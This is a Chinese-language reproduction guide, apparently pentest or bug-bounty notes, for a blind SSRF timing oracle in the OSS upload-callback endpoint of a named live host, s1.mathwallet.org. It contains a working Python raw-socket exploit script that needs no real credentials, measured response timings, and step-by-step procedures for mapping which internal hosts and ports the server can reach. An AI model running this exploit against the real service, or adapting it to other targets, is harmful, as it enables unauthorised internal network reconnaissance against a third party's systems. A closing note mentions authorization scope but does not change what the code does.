# s1 回调验签盲 SSRF 时序预言机 —— 复现步骤

## 1. 现象与原理
`POST /index.php` + `X-Rewrite-URL: /apiTools/ossUploadCallback` 是 OSS 上传回调的验签入口。
服务端先检查 `authorization` 与 `x-oss-pub-key-url` 两枚头是否存在（缺一即 403），
随后把 `x-oss-pub-key-url` 做 base64 解码得到 URL，并用服务端 HTTP 客户端**同步取回**该 URL，
取回结束后才返回 200。取回内容不回显（chunked 5B 空体）。
因此响应耗时成为「目标 host:port 是否可达」的侧信道。

关键点：`authorization` 只需存在，不校验真伪；两枚头都由请求方控制 → 无认证。

## 2. 最小复现（raw socket，Python 3）
```python
import socket, time, base64

IP, PORT = "47.251.10.66", 80          # s1.mathwallet.org
BODY = b"filename=kycPhotos%2Fprobe.txt&size=1&mimeType=text%2Fplain&height=1&width=1"
AUTH = "T1NTOmZha2UxNDA0NjoxMjM0NTY3OA=="  # 任意 base64，无需真实凭据

def probe(pub_url, timeout=20.0):
    hdr = [
        "POST /index.php HTTP/1.1",
        "Host: s1.mathwallet.org",
        "X-Rewrite-URL: /apiTools/ossUploadCallback",
        "authorization: " + AUTH,
        "x-oss-pub-key-url: " + base64.b64encode(pub_url.encode()).decode(),
        "Content-Type: application/x-www-form-urlencoded",
        "Content-Length: " + str(len(BODY)),
        "Connection: close",
    ]
    raw = ("\r\n".join(hdr) + "\r\n\r\n").encode() + BODY
    t0 = time.time(); s = socket.socket(); s.settimeout(timeout)
    s.connect((IP, PORT)); s.sendall(raw)
    buf = b""; t_first = None
    while True:
        try:
            c = s.recv(65536)
        except socket.timeout:
            s.close(); return {"url": pub_url, "t_total": round(time.time()-t0, 3), "err": "timeout"}
        if not c: break
        if t_first is None: t_first = time.time() - t0
        buf += c
    s.close()
    return {"url": pub_url, "t_first": round(t_first, 3),
            "t_total": round(time.time()-t0, 3),
            "status": buf.split(b"\r\n", 1)[0].decode("latin1")}

for u in ["http://192.0.2.1/",        # 黑洞（不在路由表 → connect 超时）
          "http://127.0.0.1:1/",      # 本机 RST → 快
          "https://s1.mathwallet.org/robots.txt"]:  # 自身可达 → 快
    print(probe(u))
```

## 3. 判据（只看耗时，不看码）
| 目标形态 | 实测总耗时 | 判定 |
|---|---|---|
| http/https 192.0.2.1（TEST-NET 黑洞） | 10.3–12.2s（11/11） | 不可达，取回阻塞到 connect 超时 |
| http://198.51.100.1/ | 10.3–10.4s | 不可达 |
| http://203.0.113.1/ | 10.3–10.4s | 不可达 |
| http://127.0.0.1:1/（RST） | 0.31–0.34s | 主机栈可达、端口关闭 |
| http://127.0.0.1:80/ | 0.32–1.17s | 本机 80 有监听 |
| https://s1.mathwallet.org/robots.txt | 0.51–0.63s | 可达 |
| https://www.mathwallet.org/robots.txt | 0.63–1.00s | 可达 |
| 不带 x-oss-pub-key-url | 403 / 0.34s | 存在性门 |

所有 200 响应：`Transfer-Encoding: chunked`、正文 5B（chunked 终止符）、`X-Powered-By: PHP/7.4.0`。

443 口径（平台代理 CONNECT s1.mathwallet.org:443）同向：黑洞 12.572/14.900s，可达 5.776/2.649s。

## 4. 判定流程
1. 打两发黑洞基线（http/https 192.0.2.1），确认稳定 ≥8s。
2. 打一发缺头对照，确认 403。
3. 再打待测 host:port，每次 2–3 发取中位数。
4. 与黑洞基线比较：接近超时量级 = 不可达；明显低一个数量级 = 有主机栈应答。
5. 注意 RST 也快 —— 只能证明主机可达，端口是否开放需结合其他面（比如用同协议请求的耗时差异/其他 oracle）进一步区分。

## 5. 失败排查
- 用 curl/requests 默认超时（<10s）会把阻塞截断成异常，看不到 10s 挂起 → 用 raw socket + 显式 20s。
- 平台代理会改写请求/耗时 → 必须裸 socket 直连源站 IP。
- 头值不是 base64(完整 URL) 时服务端可能直接 403/快速失败。
- 只看到「快」就宣称端口开放是错的（RST 也快）；必须黑洞/可达双基线。
- 期望正文回显 → 不存在，取回内容被丢弃，只能做布尔/时序判断。

## 6. 安全边界
本轮未对私网私有网段与云元数据地址发探测。复用时先确认授权范围，单目标 2–3 发、间隔 ≥0.3s，避免连接风暴。
